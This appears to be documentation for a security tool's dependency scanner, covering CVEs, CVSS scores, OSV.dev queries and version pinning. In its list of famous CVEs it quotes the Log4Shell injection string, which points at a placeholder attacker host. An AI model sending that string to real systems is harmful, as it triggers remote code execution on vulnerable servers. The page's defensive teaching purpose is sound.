# Dependency Scanning: CVE Checking with OSV.dev

## Software Composition Analysis (SCA)

Modern applications use hundreds of open-source libraries. The average Node.js project has ~700 transitive dependencies. Each library is code written by humans — and humans write vulnerable code.

**Software Composition Analysis (SCA)** inventories your dependencies and checks them against databases of known vulnerabilities (CVEs).

---

## The CVE Ecosystem

### What is a CVE?

**CVE** = Common Vulnerabilities and Exposures. It's a standardized naming system for publicly known security vulnerabilities:

```
CVE-2021-44228   ← This is Log4Shell (the most critical CVE of 2021)
 │    │    │
 │    │    └─ Unique ID within the year
 │    └─ Year discovered/published
 └─ "Common Vulnerabilities and Exposures"
```

### What is CVSS?

**CVSS** = Common Vulnerability Scoring System. A 0–10 numeric severity score:

| Score | Severity | Meaning |
|---|---|---|
| 9.0–10.0 | **Critical** | Trivially exploitable, catastrophic impact |
| 7.0–8.9 | **High** | Easy to exploit, significant impact |
| 4.0–6.9 | **Medium** | Harder to exploit or limited impact |
| 0.1–3.9 | **Low** | Difficult to exploit or minimal impact |

Log4Shell (CVE-2021-44228) scored **10.0 CVSS** — maximum severity. It allowed remote code execution with a single crafted log message.

### CVE Databases

StackGuard uses **OSV.dev** (Open Source Vulnerabilities), maintained by Google:

- **Free** — no API key required
- **Open** — all data is public
- **Comprehensive** — covers PyPI, npm, Go, RubyGems, Maven, Cargo, NuGet, and more
- **Maintained** — updated within hours of new CVE publications

Other major databases:
| Database | Owner | Focus |
|---|---|---|
| [NVD](https://nvd.nist.gov) | NIST (US Gov) | All CVEs, detailed |
| [OSV.dev](https://osv.dev) | Google | Open-source packages |
| [Snyk](https://snyk.io) | Snyk | Open-source + containers |
| [GitHub Advisory](https://github.com/advisories) | GitHub | Open-source packages |

---

## How StackGuard's DependencyScanner Works

### Step 1: Discover Manifest Files

StackGuard walks your project and finds:
```
requirements.txt    → Python (PyPI ecosystem)
package.json        → Node.js (npm ecosystem)
package-lock.json   → Node.js (exact locked versions)
go.mod              → Go
Gemfile.lock        → Ruby
```

### Step 2: Parse Dependencies

For `requirements.txt`:
```
flask==2.3.0         → ("flask", "2.3.0")
requests>=2.28.0     → ("requests", "2.28.0")
django               → ("django", "")  # No version pinned
```

### Step 3: Query OSV.dev Batch API

StackGuard uses the **batch query endpoint** for efficiency — sends all packages in one request instead of one per package:

```python
# POST https://api.osv.dev/v1/querybatch
{
  "queries": [
    {"package": {"name": "flask", "ecosystem": "PyPI"}, "version": "0.12.2"},
    {"package": {"name": "requests", "ecosystem": "PyPI"}, "version": "2.18.0"},
    {"package": {"name": "django", "ecosystem": "PyPI"}, "version": "2.0.0"}
  ]
}
```

### Step 4: Parse Response

OSV.dev returns:
```json
{
  "results": [
    {
      "vulns": [
        {
          "id": "GHSA-fg2v-w576-w4v3",
          "aliases": ["CVE-2023-30861"],
          "summary": "Flask vulnerable to possible disclosure...",
          "affected": [{"ranges": [{"events": [{"fixed": "2.3.2"}]}]}],
          "severity": [{"score": "7.5"}]
        }
      ]
    },
    ...
  ]
}
```

### Step 5: Create Findings

```python
VulnerableDependency(
    package_name="flask",
    installed_version="0.12.2",
    ecosystem="PyPI",
    severity="HIGH",       # Computed from CVSS score
    cve_ids=["CVE-2023-30861"],
    remediation="Upgrade flask to version 2.3.2 or later.",
)
```

---

## Real Examples: Famous Dependency CVEs

### Log4Shell (CVE-2021-44228) — CVSS 10.0
- **Package**: Apache Log4j 2.x (Java logging library)
- **Issue**: JNDI lookup injection — a single log line like `${jndi:ldap://attacker.com/a}` triggered remote code execution
- **Impact**: Millions of servers exposed worldwide; used by Minecraft, Apple, Amazon, Twitter
- **Fix**: Upgrade to Log4j 2.17.0+

### Django SQL Injection (CVE-2019-14234) — CVSS 9.8
- **Package**: Django < 2.1.11
- **Issue**: SQL injection via `QuerySet.order_by()`
- **Fix**: `pip install django==2.1.11`

### Requests Redirect (CVE-2023-32681) — CVSS 6.1
- **Package**: requests < 2.31.0
- **Issue**: Proxy authentication header leaked on redirect to different host
- **Fix**: `pip install requests==2.31.0`

### PyYAML RCE (CVE-2017-18342) — CVSS 9.8
- **Package**: PyYAML < 5.1
- **Issue**: `yaml.load()` without SafeLoader executes arbitrary Python
- **Fix**: Use `yaml.safe_load()` or upgrade to PyYAML >= 5.1

---

## Understanding Transitive Dependencies

The packages you install (direct dependencies) often install their own dependencies (transitive/indirect dependencies). These can also be vulnerable:

```
Your app
├── flask==2.3.0
│   ├── Werkzeug>=2.3.0  ← Indirect dependency — also needs CVE checking
│   ├── Jinja2>=3.1.2    ← Indirect dependency
│   └── click>=8.1.3     ← Indirect dependency
└── requests==2.28.0
    └── urllib3>=1.21.1  ← Indirect dependency — frequently has CVEs
```

`package-lock.json` (Node) and `Pipfile.lock` (Python) capture the exact resolved transitive dependency tree. StackGuard's `_parse_package_lock()` method scans all of these.

---

## SCA vs SAST

| Dimension | SCA (StackGuard's DependencyScanner) | SAST (StackGuard's CodeScanner) |
|---|---|---|
| What it scans | Libraries and packages you USE | Code you WRITE |
| How it finds issues | Database lookup (CVE DBs) | Pattern matching / analysis |
| False positive rate | Very low (known CVEs) | Higher (patterns can match safe code) |
| Remediation | Upgrade package version | Fix code pattern |
| Coverage | Known past vulnerabilities | Any pattern you define |

---

## Why Version Pinning Matters for Security

```
# UNPINNED — security nightmare
flask
requests
django

# PINNED — reproducible and auditable
flask==2.3.3
requests==2.31.0
django==4.2.7
```

With pinned versions:
- You know exactly what's installed
- A CVE scanner can tell you the exact affected range
- Upgrades are a deliberate choice, not automatic

With unpinned:
- `pip install flask` could install anything from 0.1 to 3.0
- You can't know if you're affected by a CVE without running the scanner
- A new vulnerability in a new version automatically becomes your problem

---

## OSV.dev API Details

The OSV.dev API has two query modes StackGuard uses:

**Single query** (one package):
```
POST https://api.osv.dev/v1/query
{"version": "1.0.0", "package": {"name": "flask", "ecosystem": "PyPI"}}
```

**Batch query** (multiple packages — StackGuard uses this):
```
POST https://api.osv.dev/v1/querybatch
{"queries": [...]}  # Up to 1000 packages per request
```

Rate limits: None for the free tier (reasonable use). Full docs at [google.github.io/osv.dev](https://google.github.io/osv.dev/).

---

## Further Reading

- [OSV.dev](https://osv.dev) — Query CVE database directly
- [NVD](https://nvd.nist.gov) — NIST's comprehensive CVE database
- [OWASP Dependency-Check](https://jeremylong.github.io/DependencyCheck/) — Open-source SCA tool
- [Snyk](https://snyk.io) — Enterprise SCA with auto-fix PRs
- [pip-audit](https://github.com/pypa/pip-audit) — Official Python package auditing tool
- [npm audit](https://docs.npmjs.com/cli/v10/commands/npm-audit) — Built into npm
